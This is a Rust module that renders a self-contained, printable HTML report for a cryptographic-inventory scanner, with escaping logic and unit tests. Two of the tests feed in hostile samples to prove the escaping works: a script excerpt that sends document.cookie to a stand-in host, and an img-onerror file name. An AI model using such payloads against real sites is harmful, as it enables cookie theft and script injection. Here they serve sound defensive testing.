//! Standalone HTML report, styled for printing.
//!
//! The format an auditor forwards. SARIF goes into a pipeline and the JSON into
//! a script; this one is read by a person who was not at the terminal, and
//! printed to PDF for a file that outlives the scan.
//!
//! # Escaping is the security surface of this module
//!
//! Every other reporter emits data. This one emits a document a browser
//! executes. A finding carries an excerpt of the scanned source, which is
//! attacker-supplied the moment somebody scans a repository they did not
//! write: a file containing `<script>` would put that script inside a report
//! an auditor opens. Everything interpolated here goes through [`escape`],
//! including the values this project produces itself - a value that is safe
//! today stops being safe the day its provenance changes, and remembering
//! which is which is exactly the reasoning that fails.
//!
//! # Three constraints the styling answers to
//!
//! **No network.** No font service, no stylesheet host, no script. The CSS is
//! inline and the fonts are a stack ending on the platform default. The design
//! system names JetBrains Mono and Inter; they are used when installed and
//! nothing is fetched when they are not.
//!
//! **Printable.** The screen rendering is dark, per the design system. Printed,
//! a dark background is unreadable and empties a cartridge, so `@media print`
//! inverts to ink on white. Same document, two supports.
//!
//! **Never colour alone.** WCAG 2.1 AA, criterion 1.4.1: the verdict and the
//! severity are written next to the colour that carries them, so a report read
//! in greyscale or by a colour-blind reader loses nothing.
//!
//! # No timestamp
//!
//! Two scans of an unchanged tree produce byte-identical documents, and a test
//! in `pqc-scan` enforces it. A generation date would break that for a line
//! nobody needs: the report describes a state of the filesystem, not a moment.

use pqc_core::compliance::{Assessment, Verdict};
use pqc_core::error::CoreError;
use pqc_core::finding::{Finding, Severity};
use pqc_core::report::{ReportFormat, ReportGenerator, ReportInput};
use std::fmt::Write as _;

const TOOL_NAME: &str = "pqc-scan";

/// Design system, as inline CSS.
///
/// Colours from the project palette. The print block is not a nicety: the
/// screen palette is dark, and a report is judged on the paper it lands on.
const STYLE: &str = "\
:root {
  --bg: #0a0e1a; --panel: #111827; --raised: #1a2332; --border: #1e293b;
  --text: #e2e8f0; --muted: #94a3b8;
  --cyan: #00d4ff; --green: #10b981; --amber: #f59e0b; --red: #ef4444;
}
* { box-sizing: border-box; }
body {
  margin: 0; padding: 2rem;
  background: var(--bg); color: var(--text);
  font-family: Inter, -apple-system, BlinkMacSystemFont, 'Segoe UI', sans-serif;
  line-height: 1.5;
}
code, .mono {
  font-family: 'JetBrains Mono', ui-monospace, SFMono-Regular, Menlo, monospace;
}
h1 { font-size: 1.5rem; margin: 0 0 0.25rem; }
h2 { font-size: 1.05rem; margin: 2rem 0 0.75rem; color: var(--muted);
     text-transform: uppercase; letter-spacing: 0.05em; }
.provenance { color: var(--muted); margin: 0 0 1.5rem; }
.counts { display: flex; flex-wrap: wrap; gap: 0.5rem; padding: 0; margin: 0;
          list-style: none; }
.counts li { background: var(--panel); border: 1px solid var(--border);
             border-radius: 4px; padding: 0.5rem 0.75rem; }
.counts .value { font-size: 1.25rem; font-weight: 600; }
.counts .label { color: var(--muted); font-size: 0.85rem; }
table { width: 100%; border-collapse: collapse; }
th, td { text-align: left; padding: 0.5rem; border-bottom: 1px solid var(--border);
         vertical-align: top; }
th { color: var(--muted); font-weight: 600; font-size: 0.85rem;
     text-transform: uppercase; letter-spacing: 0.04em; }
tbody tr:nth-child(even) { background: var(--panel); }
.location { word-break: break-all; }
.evidence { display: block; margin-top: 0.35rem; padding: 0.35rem 0.5rem;
            background: var(--raised); border-radius: 3px; color: var(--muted);
            white-space: pre-wrap; word-break: break-all; }
.badge { display: inline-block; padding: 0.1rem 0.4rem; border-radius: 3px;
         font-size: 0.8rem; border: 1px solid currentColor; white-space: nowrap; }
.critical, .high, .non-compliant { color: var(--red); }
.medium, .undetermined { color: var(--amber); }
.low, .recommendation-not-met { color: var(--cyan); }
.informational, .not-applicable { color: var(--muted); }
.compliant { color: var(--green); }
.empty { color: var(--muted); font-style: italic; }
footer { margin-top: 2rem; padding-top: 1rem; border-top: 1px solid var(--border);
         color: var(--muted); font-size: 0.85rem; }
@media print {
  /* Ink on white. The screen palette is dark, which most printers render as
     an unreadable page and an empty cartridge. */
  :root { --bg: #ffffff; --panel: #f5f5f5; --raised: #eeeeee;
          --border: #cccccc; --text: #111111; --muted: #444444;
          --cyan: #005f7a; --green: #0f6b4f; --amber: #8a5200; --red: #a11; }
  body { padding: 0; font-size: 11pt; }
  h2 { margin-top: 1.5rem; }
  tr { break-inside: avoid; }
}";

/// Standalone HTML output.
pub(crate) struct HtmlReport;

impl ReportGenerator for HtmlReport {
    fn format(&self) -> ReportFormat {
        ReportFormat::Html
    }

    fn render(&self, input: &ReportInput<'_>) -> Result<String, CoreError> {
        let mut out = String::new();

        // write! to a String cannot fail; the Result is discarded rather than
        // unwrapped, which the workspace lints forbid.
        let _ = writeln!(
            out,
            "<!DOCTYPE html>\n<html lang=\"en\">\n<head>\n\
             <meta charset=\"utf-8\">\n\
             <meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">\n\
             <title>{TOOL_NAME} report</title>\n<style>\n{STYLE}\n</style>\n\
             </head>\n<body>"
        );

        let _ = writeln!(
            out,
            "<h1>Cryptographic inventory</h1>\n\
             <p class=\"provenance\">{} {} &middot; profile <span class=\"mono\">{}</span> \
             &middot; root <span class=\"mono\">{}</span></p>",
            escape(TOOL_NAME),
            escape(env!("CARGO_PKG_VERSION")),
            escape(&input.profile.to_string()),
            escape(input.scanned_root),
        );

        write_severity_counts(&mut out, input.findings);
        write_compliance_counts(&mut out, input.assessment);
        write_findings(&mut out, input);

        let _ = writeln!(
            out,
            "<footer>Generated offline. This report contains the scanned \
             project's own code; treat it as you would that code. \
             Run with <span class=\"mono\">--anonymize</span> to strip paths \
             and excerpts before sharing.</footer>\n</body>\n</html>"
        );

        Ok(out)
    }
}

fn write_severity_counts(out: &mut String, findings: &[Finding]) {
    let _ = writeln!(out, "<h2>Findings by severity</h2>\n<ul class=\"counts\">");
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{}</span> <span class=\"label\">total</span></li>",
        findings.len()
    );
    for severity in Severity::ALL {
        let count = findings
            .iter()
            .filter(|finding| finding.severity == severity)
            .count();
        let _ = writeln!(
            out,
            "<li class=\"{0}\"><span class=\"value\">{count}</span> \
             <span class=\"label\">{0}</span></li>",
            escape(severity.as_str())
        );
    }
    let _ = writeln!(out, "</ul>");
}

/// Verdict counts, or a sentence saying no profile could be applied.
///
/// A silent section would read as "nothing to report", which is the one thing
/// it must not say.
fn write_compliance_counts(out: &mut String, assessment: Option<&Assessment>) {
    let _ = writeln!(out, "<h2>Compliance</h2>");
    let Some(assessment) = assessment else {
        let _ = writeln!(
            out,
            "<p class=\"empty\">No compliance profile was evaluated for this run.</p>"
        );
        return;
    };
    let _ = writeln!(out, "<ul class=\"counts\">");
    for verdict in Verdict::ALL {
        let _ = writeln!(
            out,
            "<li class=\"{0}\"><span class=\"value\">{1}</span> \
             <span class=\"label\">{0}</span></li>",
            escape(verdict.as_str()),
            assessment.count(verdict)
        );
    }
    let _ = writeln!(out, "</ul>");
}

fn write_findings(out: &mut String, input: &ReportInput<'_>) {
    let _ = writeln!(out, "<h2>Findings</h2>");
    if input.findings.is_empty() {
        let _ = writeln!(
            out,
            "<p class=\"empty\">No cryptographic material was found in the scanned tree. \
             That is not a clean bill of health: see the known limits of the tool.</p>"
        );
        return;
    }

    let _ = writeln!(
        out,
        "<table>\n<thead><tr>\
         <th>Location</th><th>Primitive</th><th>Severity</th>\
         <th>Verdict</th><th>Remediation</th></tr></thead>\n<tbody>"
    );

    for finding in input.findings {
        let verdict = input
            .assessment
            .and_then(|assessment| assessment.verdict(&finding.id));

        let _ = write!(
            out,
            "<tr>\n<td class=\"location mono\">{}",
            escape(&finding.location.to_string())
        );
        if let Some(evidence) = &finding.evidence {
            let _ = write!(out, "<code class=\"evidence\">{}</code>", escape(evidence));
        }
        let _ = writeln!(out, "</td>");

        let _ = write!(
            out,
            "<td class=\"mono\">{}",
            escape(finding.algorithm.as_str())
        );
        if finding.strength.is_known() {
            let _ = write!(
                out,
                "<br><span class=\"label\">{}</span>",
                escape(&finding.strength.to_string())
            );
        }
        let _ = writeln!(out, "</td>");

        let _ = writeln!(
            out,
            "<td><span class=\"badge {0}\">{0}</span> {1}</td>",
            escape(finding.severity.as_str()),
            finding.score.value()
        );

        match verdict {
            Some(verdict) => {
                let _ = writeln!(
                    out,
                    "<td><span class=\"badge {0}\">{0}</span></td>",
                    escape(verdict.as_str())
                );
            }
            None => {
                let _ = writeln!(out, "<td class=\"empty\">not evaluated</td>");
            }
        }

        match &finding.remediation {
            Some(remediation) => {
                let _ = write!(
                    out,
                    "<td>{}",
                    escape(&remediation.target.instruction(&finding.algorithm))
                );
                if let Some(caveat) = &remediation.caveat {
                    let _ = write!(out, "<br><span class=\"label\">{}</span>", escape(caveat));
                }
                let _ = writeln!(out, "</td>");
            }
            None => {
                let _ = writeln!(out, "<td class=\"empty\">none</td>");
            }
        }

        let _ = writeln!(out, "</tr>");
    }

    let _ = writeln!(out, "</tbody>\n</table>");
}

/// HTML text escaping, applied to everything interpolated into the document.
///
/// The five characters are those that change the meaning of markup. The
/// apostrophe is included even though the attributes here are double-quoted:
/// an escape function whose correctness depends on how its callers quote is a
/// function that breaks the day a caller changes.
fn escape(raw: &str) -> String {
    let mut escaped = String::with_capacity(raw.len());
    for character in raw.chars() {
        match character {
            '&' => escaped.push_str("&amp;"),
            '<' => escaped.push_str("&lt;"),
            '>' => escaped.push_str("&gt;"),
            '"' => escaped.push_str("&quot;"),
            '\'' => escaped.push_str("&#39;"),
            other => escaped.push(other),
        }
    }
    escaped
}

#[cfg(test)]
#[allow(clippy::expect_used)]
mod tests {
    use super::{escape, HtmlReport};
    use pqc_core::algorithm::{AlgorithmId, MigrationTarget};
    use pqc_core::compliance::{Assessment, ComplianceProfile, ComplianceRuleSet, Verdict};
    use pqc_core::detector::DetectorKind;
    use pqc_core::finding::{
        Finding, FindingId, KeyStrength, Location, Remediation, RiskScore, Severity,
    };
    use pqc_core::report::{ReportGenerator, ReportInput};
    use pqc_rules::StaticProfile;
    use std::num::NonZeroU32;
    use std::path::PathBuf;

    fn finding(evidence: Option<&str>) -> Finding {
        Finding {
            id: FindingId::new("PY-SHA-1-0001"),
            detector: DetectorKind::StaticSource,
            algorithm: AlgorithmId::new("SHA-1"),
            strength: KeyStrength::Unknown,
            location: Location {
                path: PathBuf::from("app.py"),
                line: NonZeroU32::new(18),
                column: NonZeroU32::new(12),
            },
            severity: Severity::High,
            score: RiskScore::new(70).expect("in range"),
            evidence: evidence.map(str::to_owned),
            remediation: Some(Remediation {
                target: MigrationTarget::Direct(AlgorithmId::new("SHA3-256")),
                command: None,
                caveat: None,
            }),
        }
    }

    fn render(findings: &[Finding]) -> String {
        let profile = ComplianceProfile::Anssi2026;
        let rules = StaticProfile::for_profile(&profile).expect("built-in profile");
        let mut assessment = Assessment::new(profile.clone());
        for finding in findings {
            assessment.record(
                finding.id.clone(),
                rules
                    .evaluate(finding)
                    .expect("a built-in table never conflicts"),
            );
        }
        HtmlReport
            .render(&ReportInput {
                findings,
                profile: &profile,
                assessment: Some(&assessment),
                scanned_root: "/srv/app",
            })
            .expect("html rendering cannot fail")
    }

    #[test]
    fn an_excerpt_cannot_inject_markup() {
        // The whole reason this module escapes. A scanned file is
        // attacker-supplied the moment somebody points the tool at a repository
        // they did not write, and this document is opened in a browser.
        let hostile = "<script>fetch('http://x/'+document.cookie)</script>";
        let document = render(&[finding(Some(hostile))]);
        assert!(
            !document.contains("<script>fetch"),
            "an excerpt reached the document as live markup"
        );
        assert!(
            document.contains("&lt;script&gt;fetch"),
            "the excerpt was dropped instead of escaped"
        );
        // The only <script> in the document must be none at all: this reporter
        // emits no script of its own, so the tag has no legitimate use here.
        assert!(!document.contains("<script"), "the report carries a script");
    }

    #[test]
    fn every_special_character_is_escaped() {
        assert_eq!(escape("a&b"), "a&amp;b");
        assert_eq!(escape("<i>"), "&lt;i&gt;");
        assert_eq!(escape("\"x\""), "&quot;x&quot;");
        assert_eq!(escape("it's"), "it&#39;s");
        assert_eq!(escape("plain"), "plain");
    }

    #[test]
    fn a_hostile_path_is_escaped_too() {
        // Paths come from the filesystem, which is no more trustworthy than
        // the file contents. A directory can be named with angle brackets.
        let mut crafted = finding(None);
        crafted.location.path = PathBuf::from("<img src=x onerror=alert(1)>.py");
        let document = render(&[crafted]);
        assert!(!document.contains("<img src=x"));
        assert!(document.contains("&lt;img src=x"));
    }

    #[test]
    fn the_document_is_self_contained() {
        // Zero network is a property of the tool, and a report that fetches a
        // font or a stylesheet on opening would break it on the auditor's
        // machine rather than on ours.
        let document = render(&[finding(Some("hashlib.sha1(x)"))]);
        for external in ["http://", "https://", "//fonts.", "<link", "@import"] {
            assert!(
                !document.contains(external),
                "the report reaches for {external}"
            );
        }
    }

    #[test]
    fn the_same_scan_renders_the_same_document() {
        // No timestamp, no counter, no ordering by hash map. Two runs over an
        // unchanged tree must be byte-identical, or a diff between two reports
        // is unreadable.
        let findings = [finding(Some("hashlib.sha1(x)"))];
        assert_eq!(render(&findings), render(&findings));
    }

    #[test]
    fn the_verdict_is_written_not_only_coloured() {
        // WCAG 2.1 AA, criterion 1.4.1. A report printed in greyscale must
        // still say what it concluded.
        let document = render(&[finding(None)]);
        assert!(document.contains("non-compliant"));
        assert!(document.contains("high"));
    }

    #[test]
    fn an_empty_scan_says_what_it_means() {
        let document = render(&[]);
        assert!(document.contains("No cryptographic material"));
        assert!(
            document.contains("not a clean bill of health"),
            "an empty report must not read as an all-clear"
        );
    }

    #[test]
    fn a_run_without_a_profile_says_so() {
        let profile = ComplianceProfile::Anssi2026;
        let document = HtmlReport
            .render(&ReportInput {
                findings: &[finding(None)],
                profile: &profile,
                assessment: None,
                scanned_root: "/srv/app",
            })
            .expect("html rendering cannot fail");
        assert!(document.contains("No compliance profile was evaluated"));
        assert!(document.contains("not evaluated"));
    }

    #[test]
    fn every_verdict_has_a_style() {
        // A verdict with no rule in the stylesheet renders as plain text: the
        // colour disappears silently while the table still looks complete.
        for verdict in Verdict::ALL {
            assert!(
                super::STYLE.contains(&format!(".{}", verdict.as_str())),
                "{} has no style",
                verdict.as_str()
            );
        }
        for severity in Severity::ALL {
            assert!(
                super::STYLE.contains(&format!(".{}", severity.as_str())),
                "{} has no style",
                severity.as_str()
            );
        }
    }
}
